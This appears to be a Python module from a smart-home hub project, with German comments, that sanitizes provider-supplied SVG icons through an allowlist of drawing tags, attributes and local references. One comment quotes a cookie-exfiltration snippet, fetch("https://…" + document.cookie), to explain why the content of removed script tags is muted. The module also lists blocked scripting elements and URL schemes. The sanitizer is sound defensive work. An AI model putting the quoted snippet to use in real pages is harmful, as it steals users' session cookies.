"""Provider-SVG so weit einkochen, dass jeder Renderer es blind einsetzen darf.

Ein Provider darf eigene Symbole mitbringen -- ein Zigbee-Router soll wie
ein Router aussehen und nicht wie ein Punkt --, und die kommen als
SVG-Markup. Markup ist Code, und Code aus einer fremden Quelle ist genau
die Stelle, an der eine Zeichnung zu einem Sicherheitsproblem wird.

**Wo die Grenze liegt, und warum hier.**

Ein fremder Renderer-Entwickler fragte: "Darf ich das blind ins DOM
setzen?" Die Antwort war bis heute "vermutlich schon" -- und das ist
keine. Entweder der Hub sichert es zu, oder *jeder* Renderer muss selbst
saeubern: in JavaScript, in Rust, in Kotlin, jeder auf seine Art, jeder
mit seinen eigenen Luecken. Eine Zusicherung an einer Stelle ist billiger
als dieselbe Arbeit an jeder.

Also hier, und normativ: **Was der Hub ausliefert, ist einsetzbar.**

**Wovor das schuetzt, und wovor nicht.**

Nicht vor einem boesartigen Provider. Der laeuft als Integration in Home
Assistant, hat Python und damit ohnehin alles -- ihn ueber sein Icon
aufzuhalten waere die Tuer abschliessen, waehrend die Wand fehlt.

Sondern vor dem Weg, den ein gutartiger Provider unbeabsichtigt oeffnet:
Er baut einen Symbolsatz aus etwas, das von aussen kommt -- ein
Geraetename aus dem Netz, ein Feld aus einer Cloud-Antwort, ein
Herstellerstring aus einem Mesh. Dann sitzt die fremde Eingabe nicht beim
Provider, sondern bei dem Geraet, das sich meldet, und ein
`<script>`-Tag darin liefe im Panel des Nutzers.

**Erlaubt wird, was zeichnet.**

Formen, Pfade, Gruppen, Text, Verlaeufe -- und von den Attributen die,
die Geometrie und Farbe beschreiben. Nicht erlaubt: alles, was ausfuehrt
(`script`, `on*`), alles, was nachlaedt (`image`, `use` mit externem
Ziel, `foreignObject`), und jede URL, die nicht auf dieselbe Zeichnung
zeigt. Ein Verweis auf `#gradient-a` ist ein Verweis in dieselbe Datei;
`url(https://…)` ist ein Aufruf nach draussen und verraet allein durch
den Abruf, dass dieses Haus dieses Panel gerade offen hat.

Weggelassen statt abgelehnt: Ein Symbol, das zu 90 % zeichnet und dessen
`onload` fehlt, ist ein brauchbares Symbol. Ein abgelehntes waere ein
Punkt -- und Punkte sind genau das, was dieses Projekt abschaffen will.
"""

from __future__ import annotations

import re
from html.parser import HTMLParser
from typing import Any

# Was zeichnet. Bewusst ohne `image`, `use` und `foreignObject`: die
# ersten beiden koennen nachladen, das dritte holt HTML in die Zeichnung
# und damit alles wieder herein, was hier gerade herausfliegt.
ALLOWED_TAGS = frozenset({
    "svg", "g", "defs", "title", "desc", "symbol",
    "path", "rect", "circle", "ellipse", "line", "polyline", "polygon",
    "text", "tspan", "textpath",
    "lineargradient", "radialgradient", "stop", "clippath", "mask",
    "pattern", "marker",
})

# Geometrie, Farbe, Form. Kein `href`, kein `xlink:href`, kein `style`:
# `style` traegt `url(...)` und damit denselben Weg nach draussen noch
# einmal, nur in einer Sprache, die niemand hier parsen will.
ALLOWED_ATTRS = frozenset({
    "d", "cx", "cy", "r", "rx", "ry", "x", "y", "x1", "y1", "x2", "y2",
    "width", "height", "points", "transform", "viewbox", "preserveaspectratio",
    "fill", "fill-rule", "fill-opacity", "stroke", "stroke-width",
    "stroke-linecap", "stroke-linejoin", "stroke-dasharray",
    "stroke-dashoffset", "stroke-opacity", "stroke-miterlimit",
    "opacity", "offset", "stop-color", "stop-opacity",
    "gradientunits", "gradienttransform", "spreadmethod",
    "clip-path", "clip-rule", "mask", "marker-end", "marker-start",
    "patternunits", "maskunits", "clippathunits", "markerwidth",
    "markerheight", "refx", "refy", "orient",
    "font-size", "font-family", "font-weight", "text-anchor",
    "dominant-baseline", "letter-spacing", "class", "id",
    "xmlns", "version",
})

_SELF_CLOSING = frozenset({
    "path", "rect", "circle", "ellipse", "line", "polyline", "polygon",
    "stop", "use",
})

# SVG unterscheidet Gross- und Kleinschreibung, `HTMLParser` nicht.
#
# Der Parser oben reicht jeden Namen kleingeschrieben weiter, und die
# Listen sind deshalb klein geschrieben. Aufgeschrieben werden MUSS
# aber, was SVG wirklich heisst: `viewBox` und `viewbox` sind zwei
# verschiedene Dinge, und `<lineargradient>` ist gar kein Element.
#
# Ein Browser repariert beides beim Einsetzen per `innerHTML` -- er
# kennt die Tabelle, die hier steht, und wendet sie auf Fremdinhalt an.
# Deshalb ist es dem eingebauten Renderer nie aufgefallen. Wer dasselbe
# Symbol als XML liest -- `DOMParser("image/svg+xml")`, eine Datei auf
# der Platte, ein Renderer, der nicht in einem Browser laeuft --,
# bekommt ein Symbol ohne `viewBox` und einen Verlauf, den es nicht
# gibt. Genau der Fall, den dieses Projekt zusagt.
_CANONICAL_TAGS = {
    "lineargradient": "linearGradient",
    "radialgradient": "radialGradient",
    "clippath": "clipPath",
    "textpath": "textPath",
}

_CANONICAL_ATTRS = {
    "viewbox": "viewBox",
    "preserveaspectratio": "preserveAspectRatio",
    "gradientunits": "gradientUnits",
    "gradienttransform": "gradientTransform",
    "spreadmethod": "spreadMethod",
    "patternunits": "patternUnits",
    "maskunits": "maskUnits",
    "clippathunits": "clipPathUnits",
    "markerwidth": "markerWidth",
    "markerheight": "markerHeight",
    "refx": "refX",
    "refy": "refY",
}

# Nur Verweise in dieselbe Zeichnung. `url(#a)` ja, alles mit einem
# Doppelpunkt nein -- das faengt `javascript:`, `data:` und `https:` in
# einem, und keines davon hat in einem Symbol etwas zu suchen.
_LOCAL_REF = re.compile(r"^\s*url\(\s*['\"]?#[\w.-]+['\"]?\s*\)\s*$")
_HAS_SCHEME = re.compile(r"[a-zA-Z][a-zA-Z0-9+.-]*\s*:")


def _attribute_survives(name: str, value: str) -> bool:
    if name.startswith("on") or name not in ALLOWED_ATTRS:
        return False
    if "url(" in value.lower():
        return bool(_LOCAL_REF.match(value))
    # Ein Wert, der ein Schema traegt, will irgendwohin. Farben, Zahlen
    # und Pfaddaten tun das nie.
    return not _HAS_SCHEME.search(value)


class _Sieve(HTMLParser):
    """Alles, was zeichnet, wieder aufschreiben -- und sonst nichts.

    Neu aufgebaut statt herausgeschnitten. Wer Verbotenes entfernt,
    muss jede Schreibweise kennen, in der es auftreten kann; wer nur
    Erlaubtes hinschreibt, muss das nie -- was er nicht versteht, kommt
    nicht mit.
    """

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.out: list[str] = []
        # Wie tief wir gerade in etwas stecken, das nicht mitkommt.
        #
        # Den Tag wegzulassen reicht nicht: `<script>` verschwand, und
        # sein Inhalt blieb als Text stehen -- harmlos, weil maskiert,
        # aber `fetch("https://…" + document.cookie)` stand danach
        # lesbar im Symbol. Ein Sieb, das den Loeffel wegnimmt und die
        # Suppe behaelt, hat die Aufgabe missverstanden.
        self._muted = 0

    def _open(self, tag: str, attrs: list[tuple[str, str | None]], closing: bool) -> None:
        if tag not in ALLOWED_TAGS:
            if not closing and tag not in _SELF_CLOSING:
                self._muted += 1
            return
        if self._muted:
            return
        kept = [
            f'{_CANONICAL_ATTRS.get(name, name)}="{_escape(value)}"'
            for name, value in attrs
            if value is not None and _attribute_survives(name, value)
        ]
        head = " ".join([_CANONICAL_TAGS.get(tag, tag), *kept])
        self.out.append(f"<{head}/>" if closing or tag in _SELF_CLOSING else f"<{head}>")

    def handle_starttag(self, tag, attrs):
        self._open(tag, attrs, closing=False)

    def handle_startendtag(self, tag, attrs):
        self._open(tag, attrs, closing=True)

    def handle_endtag(self, tag):
        if tag not in ALLOWED_TAGS:
            self._muted = max(0, self._muted - 1)
            return
        if self._muted:
            return
        if tag not in _SELF_CLOSING:
            self.out.append(f"</{_CANONICAL_TAGS.get(tag, tag)}>")

    def handle_data(self, data):
        # Text in `<title>` oder `<text>` gehoert dazu; alles andere
        # zwischen Formen ist Weissraum und schadet nicht. Text *in*
        # etwas Weggelassenem gehoert nirgendwohin.
        if self._muted:
            return
        self.out.append(_escape(data))


def _escape(value: str) -> str:
    return (
        str(value)
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )


def clean_svg(markup: object, limit: int = 16_384) -> str:
    """Ein Symbol, das jeder Renderer ohne weitere Pruefung setzen darf.

    Leer, wenn nichts uebrigbleibt oder nichts hereinkam -- und der
    Aufrufer faellt dann auf das MDI-Icon zurueck, das der Node ohnehin
    nennt. Ein Symbol ist eine Verbesserung, nie eine Voraussetzung.

    `limit` ist kein Sicherheits-, sondern ein Anstandsbegrenzer: ein
    Symbol von einem halben Megabyte ist kein Symbol, und es faehrt bei
    jeder Aktualisierung ueber die Leitung.
    """
    if not isinstance(markup, str) or not markup.strip():
        return ""
    if len(markup) > limit:
        return ""
    sieve = _Sieve()
    try:
        sieve.feed(markup)
        sieve.close()
    except Exception:  # noqa: BLE001 -- kaputtes Markup ist kein Symbol
        return ""
    cleaned = "".join(sieve.out).strip()
    return cleaned if "<svg" in cleaned.lower() else ""


def clean_icon_set(icon_set: object) -> dict[str, Any]:
    """Einen ganzen Symbolsatz durch dasselbe Sieb.

    Die Farbe daneben (`default_color`) ist keine URL und kein Markup,
    aber sie landet in einem Stylesheet -- also darf auch sie nichts
    tragen, was dort eine Klammer oeffnet.
    """
    if not isinstance(icon_set, dict):
        return {}
    cleaned: dict[str, Any] = {}
    for key, entry in icon_set.items():
        if not isinstance(entry, dict):
            continue
        svg = clean_svg(entry.get("svg"))
        if not svg:
            continue
        kept: dict[str, Any] = {"svg": svg}
        colour = entry.get("default_color")
        if isinstance(colour, str) and _CLEAN_COLOUR.match(colour):
            kept["default_color"] = colour
        cleaned[str(key)] = kept
    return cleaned


# Farbnamen, Hex, rgb()/hsl(). Kein `url()`, kein `expression`, keine
# Anfuehrungszeichen -- eine Farbe braucht davon nichts.
_CLEAN_COLOUR = re.compile(r"^[a-zA-Z0-9#(),.%\s/-]{1,64}$")
